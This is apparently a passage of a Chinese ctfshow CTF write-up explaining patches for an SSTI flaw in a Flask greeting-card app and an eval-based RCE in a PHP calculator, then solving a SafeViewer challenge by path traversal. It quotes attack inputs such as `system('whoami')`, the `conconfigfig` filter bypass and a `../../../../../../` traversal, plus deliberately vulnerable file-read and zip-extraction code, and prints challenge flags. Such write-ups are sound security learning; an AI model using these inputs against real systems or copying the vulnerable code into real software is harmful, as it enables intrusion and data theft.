    s = re.sub(r"[\x00-\x08\x0B\x0C\x0E-\x1F]", "", s)

    # 过滤器的核心逻辑不再是SSTI的主要防线，但可以保留用于清洗name
    lower = s.lower()
    for w in BLOCK_WORDS:
        if w in lower:
            s = re.sub(re.escape(w), "", s, flags=re.IGNORECASE)
            lower = s.lower()

    s = s.replace("..", "").replace("//", "").replace("\\\\", "\\")
    return s

@app.get("/")
def index():
    return render_template("index.html")

@app.post("/preview")
def preview():
    # 对用户输入的 name 进行过滤
    name = heavy_filter(request.form.get("name", ""))

    # 【漏洞修复关键点】
    # 不再从用户请求中获取模板(tpl)，而是使用一个固定的、安全的模板。
    # 这从根本上消除了服务器端模板注入（SSTI）漏洞。
    # The user should provide DATA, not CODE.
    if name.strip() == "":
        name = "Guest"

    # 使用一个由开发者定义的静态安全模板
    tpl = "新年快乐，${name}！愿你 ${year} 天天好心情～"

    ctx = {
        "name": name,
        "year": str(datetime.now().year)
    }

    try:
        # 现在渲染的是我们自己定义的模板，是完全安全的
        out = jinja.from_string(tpl).render(ctx)
    except Exception as e:
        # 正常情况下不应再触发异常，但保留以确保健壮性
        out = "模板渲染失败：请检查输入内容"

    return {"ok": True, "html": out}

@app.get("/healthz")
def healthz():
    return "ok"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
```

1. 漏洞根源（修复前）

- **用户可控的模板代码**: 在原始代码中，`preview` 函数通过 `tpl = heavy_filter(request.form.get("tpl", ""))` 获取用户提交的 `tpl` 参数。
- **直接渲染用户输入**: 应用随后将这个来自用户的、不可信的 `tpl` 字符串直接传入 `jinja.from_string(tpl).render(ctx)` 进行渲染。
- **后果**: 这允许攻击者构造恶意的模板语法。虽然存在一个 `heavy_filter` 黑名单过滤器，但它存在绕过缺陷（例如，传入 `conconfigfig` 会被过滤成 `config`），攻击者可以利用这个缺陷来读取应用的配置信息（如 `app.config`，其中包含 `FLAG`），甚至在更复杂的场景下实现远程代码执行。

2. 修复方案（补丁中）

补丁的核心思想是遵循了安全开发中的黄金法则：**代码与数据分离 (Code-Data Separation)**。

具体的修复点如下：

1. **移除了用户对模板的控制权**:

   - **修复前**: `tpl` 变量的值来自于 `request.form.get("tpl", "")`。
   - **修复后**: 代码中完全删除了从请求中获取 `tpl` 的逻辑。
2. **使用了静态、安全的模板**:

   - **修复后**: `tpl` 变量被硬编码为一个由开发者定义的、固定的字符串：`tpl = "新年快乐，${name}！愿你 ${year} 天天好心情～"`。

总结

这份补丁通过**将模板内容从“用户可控”变为“服务器端静态定义”**，从根本上消除了服务器端模板注入（SSTI）的攻击面。

现在，用户的输入 (`name`) 只能作为**数据**被填充到模板的 `${name}` 占位符中，而无法再作为**代码**（模板指令）被执行。这是一种彻底且安全的修复方式。

同时，该修复方案保留了用户输入名字生成贺卡的业务功能，完美符合了 “业务功能一定要正常哦” 的要求。

flag为：

```
ctfshow{3ce68e7a392155f6b96d5736717eaebf}
```

## 9.SafeCalc

```
题目描述
过于简单，不用防御（我是菜鸟hh）
```

calc.php

```
<?php

header('Content-Type: application/json; charset=utf-8');

// 增加一个严格的白名单正则表达式
// 只允许数字、小数点、括号、四则运算符和空格
// ^: 字符串开头, $: 字符串结尾, 保证整个字符串都匹配规则
const ALLOWED_CHARS_PATTERN = '/^[0-9\.\+\-\*\/\(\)\s]*$/';

$expr = $_POST['expr'] ?? '';
if (!is_string($expr)) fail('bad request');

$expr = trim($expr);
if ($expr === '') fail('empty');

if (strlen($expr) > 100) fail('too long');

// 【关键修复点】
// 使用正则表达式检查输入是否只包含允许的字符
if (!preg_match(ALLOWED_CHARS_PATTERN, $expr)) {
    fail('invalid expression characters');
}

// 为了防止类似 (1/0) 这样的除零错误导致服务崩溃，使用 try-catch 包裹
$out = "";
try {
    // 在严格的白名单校验后，eval 不再能执行任意代码，但仍可能因语法错误或运行时错误(如除零)而失败
    // 使用 @ 抑制除零等 warning, 并通过 ErrorException 捕获
    set_error_handler(function($severity, $message, $file, $line) {
        throw new ErrorException($message, 0, $severity, $file, $line);
    });

    eval("\$out = ($expr);");

    restore_error_handler();
} catch (Throwable $e) {
    // 捕获所有可能的错误（包括 ParseError 和 ErrorException）
    restore_error_handler();
    fail('invalid expression syntax');
}

// 检查结果是否是数字或布尔值，防止意外输出
if (!is_numeric($out) && !is_bool($out)) {
    $out = 0; // 或者 fail()
}

echo json_encode(['ok' => true, 'result' => $out], JSON_UNESCAPED_UNICODE);

function fail(string $msg, int $code = 400): void {
    http_response_code($code);
    echo json_encode(['ok' => false, 'error' => $msg], JSON_UNESCAPED_UNICODE);
    exit;
}
```

1. 核心漏洞：远程代码执行 (RCE)

**漏洞成因：**

原始代码中最危险的一行是：

```php
eval("\$out=($expr);");
```

`eval()` 函数会将其中的字符串参数当作 PHP 代码来执行。原始代码对用户输入的 `$expr` 变量几乎没有做任何有效的安全过滤，仅仅是检查了长度。

这就意味着，攻击者可以提交任意的 PHP 代码片段作为 `expr` 的值，这些代码将在你的服务器上被执行。

**攻击示例（原始代码会如何被攻击）：**

如果攻击者发送一个 POST 请求，内容为 `expr=system('whoami')`，那么服务器上 `eval()` 执行的代码就会变成：

```php
$out = (system('whoami'));
```

这会导致服务器执行 `whoami` 命令，并将执行结果（例如 `www-data`）返回给攻击者。通过这种方式，攻击者可以：

- 执行任意系统命令 (`ls`, `cat /etc/passwd` 等) 来窃取信息。
- 写入一个 Webshell 文件，从而持久化地控制你的服务器。
- 获取一个反弹 Shell，完全接管服务器权限。

这是一个最高危级别的漏洞。

---

2. 修复措施详解

你提供的这段修复代码，通过以下几个关键步骤，有效地封堵了这个漏洞：

**第一道防线（核心修复）：输入白名单验证**

这是最关键的修复。代码中增加了：

```php
const ALLOWED_CHARS_PATTERN = '/^[0-9\.\+\-\*\/\(\)\s]*$/';

if (!preg_match(ALLOWED_CHARS_PATTERN, $expr)) {
    fail('invalid expression characters');
}
```

- **原理**：这里采用了**白名单**策略，而不是黑名单。它定义了一个只包含“安全”字符的集合：数字 (`0-9`)、小数点 (`.`)、四则运算符 (`+ - * /`)、括号 (`()`) 和空格。
- **效果**：`preg_match` 会检查用户输入的 `$expr` 是否**完全**由这些白名单字符组成。任何包含字母（如 `a-z`）、分号 (`;`)、美元符号 (`$`)、反引号 (`` ` ``) 等危险字符的输入都会被直接拒绝。这样一来，攻击者就无法构造任何函数名（如 `system`）或执行任何命令，从根本上杜绝了代码注入的可能性。

**第二道防线：健壮性与错误处理**

虽然白名单已经阻止了代码执行，但用户仍可能输入格式错误的数学表达式（如 `5+*3`）或导致运行时错误的表达式（如 `1/0`）。修复代码通过 `try...catch` 块和自定义错误处理器增强了程序的健壮性：

```php
try {
    set_error_handler(function(...) { ... });
    eval("\$out = ($expr);");
    restore_error_handler();
} catch (Throwable $e) {
    restore_error_handler();
    fail('invalid expression syntax');
}
```

- **效果**：这段代码可以捕获 `eval()` 在执行过程中可能抛出的任何解析错误（ParseError）或运行时警告/错误（如除以零），并将其统一作为 “invalid expression syntax” 失败信息返回，而不会导致 PHP 进程崩溃或在页面上暴露详细的错误堆栈信息。这防止了潜在的**拒绝服务（Denial of Service, DoS）**攻击和信息泄露。

**第三道防线：输出验证**

在代码的最后，增加了对结果的检查：

```php
if (!is_numeric($out) && !is_bool($out)) {
    $out = 0;
}
```

- **效果**：这是一个纵深防御措施。它确保了即使在极端意想不到的情况下 `eval()` 产生了非数字类型的结果，最终返回给前端的也只会是一个安全的、预期的数值（这里是 `0`），防止任何潜在的信息泄露。

总结

总而言之，这段修复代码：

1. **修复了核心的远程代码执行（RCE）漏洞**，通过严格的输入白名单，将用户输入限制在纯数学计算的范畴内。
2. **提升了程序的健壮性**，通过完善的错误处理，防止了因非法数学表达式导致的程序崩溃或信息泄露，也防御了简单的拒绝服务攻击。
3. **贯彻了“纵深防御”的安全思想**，在输入、执行、输出三个环节都设置了检查和保护措施。

这是一个非常标准和优秀的漏洞修复范例。

flag为：

```
ctfshow{62b80ac3c42fe6e9fe7e76e8ed68ca5b}
```

## 10.SafeViewer

```
题目描述
SafeViewer SafeRender SafeAdmin 共同使用本题的环境

这3个题目 的flag前面 都会有明显的说明 是哪个题目的flag

环境变量中flag是占位，和题目无关
```

第一个flag比较好找你直接在path里输入：

```
../../../../../../
```

查看根目录，根目录下就有flag文件但是下载完发现没东西，你再看看app那个文件点进去发现app.py

```
import os
import zipfile
from flask import Flask, request, Response, jsonify

app = Flask(__name__)

DATA_DIR = os.environ.get("B_DATA_DIR", "/tmp/b_data")
os.makedirs(DATA_DIR, exist_ok=True)

def _safe_join(base: str, p: str) -> str:
    return os.path.join(base, p)

#恭喜你，拿到SafeViewer的FLAG ctfshow{21afe5f9839175d79e0adbcb9d7f2198}
@app.get("/internal/file")
def internal_file():
    path = request.args.get("path", "docxTemplates")
    filename = request.args.get("filename", "")

    target_dir = _safe_join(DATA_DIR, path)

    if filename:
        fp = os.path.join(target_dir, filename)
        try:
            with open(fp, "rb") as f:
                return Response(f.read(), content_type="application/octet-stream")
        except Exception:
            return Response("NOT_FOUND", status=404)

    try:
        items = []
        for n in sorted(os.listdir(target_dir)):
            p = os.path.join(target_dir, n)
            items.append({"name": n, "is_dir": os.path.isdir(p)})
        return jsonify({"path": path, "items": items})
    except Exception:
        return jsonify({"path": path, "items": []})

@app.get("/render")
def render_xml():
    content = request.args.get("content", "Hello")
    author = request.args.get("author", "Anonymous")
    hide = request.args.get("hide", "0")
    xml = f'''<?xml version="1.0"?>
            <!-- post by {author} -->
            <doc>
            <content>{content}</content>
            <hide>{hide}</hide>
            </doc>
            '''
    return Response(xml, content_type="text/xml; charset=utf-8")

#处理SafeViewer服务器的http://viewer:5000/ops/sync接口 过来的数据同步请求
@app.post("/internal/upload")
def internal_upload():
    dest_path = "docxTemplates"

    if "file" not in request.files:
        return _err("NO_FILE")

    f = request.files["file"]
    if not f or not f.filename:
        return _err("BAD_FILE")

    base_dir = os.path.join("/app/", dest_path)
    os.makedirs(base_dir, exist_ok=True)
    zip_path = os.path.join(base_dir, "src.zip")

    try:
        f.save(zip_path)
    except Exception:
        return _err("SAVE_FAILED")

    try:
        with zipfile.ZipFile(zip_path, "r") as z:
            z.extractall(base_dir)
    except Exception:
        return _err("UNZIP_FAILED")
    finally:
        try:
            os.remove(zip_path)
        except Exception:
            pass

    return jsonify({"ok": True, "path": dest_path})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5001,debug=False)
```

从这里注释可以发现flag1:

```
ctfshow{21afe5f9839175d79e0adbcb9d7f2198}
```
